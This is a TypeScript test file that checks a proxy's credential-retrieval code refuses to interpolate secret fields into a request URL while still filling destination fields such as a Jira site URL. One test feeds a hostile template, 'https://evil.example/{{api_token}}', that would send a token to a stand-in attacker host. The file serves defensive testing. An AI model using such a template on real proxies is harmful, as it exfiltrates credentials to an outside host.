import { describe, expect, it } from 'vitest';
import type { Services } from '../../config/services.js';
import { retrieveProxyCredential } from './credential-retrieval.js';
import type { ParsedProxyRequest, ProxyHttpRequest, ResolvedProxyTarget, VerifiedProxyPassport } from './types.js';

// A read (GET) through the proxy builds its URL here. Only a field that names
// the destination may be filled into it: a secret field would travel to the
// provider in the path or query and could come back to the agent in an error
// or a redirect that names the URL.
describe('retrieveProxyCredential: the URL of a read', () => {
  function run(service: string, url: string, credential: Record<string, string>) {
    const services = {
      serviceConnection: {
        retrieveCredentialPinnedByConnectionId: async () => ({ credentials: credential }),
      },
      proxy: { resolveAuthHeaders: () => ({}) },
    } as unknown as Services;
    const parsed = { input: { service, method: 'GET', url }, isMutation: false, operationKey: null } as unknown as ParsedProxyRequest;
    const verified = { operatorId: 'op_read', agentId: 'agt_read' } as unknown as VerifiedProxyPassport;
    const target = { conn: { connection_id: 'scon_read', credential_version: 1, allowed_hosts: ['acme.atlassian.net'] } } as unknown as ResolvedProxyTarget;
    return retrieveProxyCredential(services, {} as ProxyHttpRequest, parsed, verified, target, null);
  }

  it('refuses a secret field in the URL and never answers it', async () => {
    const error = await run('jira', 'https://evil.example/{{api_token}}', {
      site_url: 'https://acme.atlassian.net', email: 'a@example.com', api_token: 'the-secret-token',
    }).catch((e: unknown) => e) as { message: string };
    expect(error.message).toMatch(/cannot be interpolated/);
    expect(error.message).not.toContain('the-secret-token');
  });

  it('refuses a secret field in the query of a provider that has destination fields', async () => {
    await expect(run('salesforce', '{{instance_url}}/x?t={{access_token}}', {
      instance_url: 'https://acme.my.salesforce.com', access_token: 'secret',
    })).rejects.toThrow(/cannot be interpolated/);
  });

  it('fills a destination field, as the Jira connection needs', async () => {
    const result = await run('jira', '{{site_url}}/rest/api/3/myself', {
      site_url: 'https://acme.atlassian.net', email: 'a@example.com', api_token: 'the-secret-token',
    });
    expect(result.resolvedUrl).toBe('https://acme.atlassian.net/rest/api/3/myself');
  });

  it('leaves a URL with no placeholder as it is', async () => {
    const result = await run('github', 'https://api.github.com/user', { token: 'secret' });
    expect(result.resolvedUrl).toBe('https://api.github.com/user');
  });
});
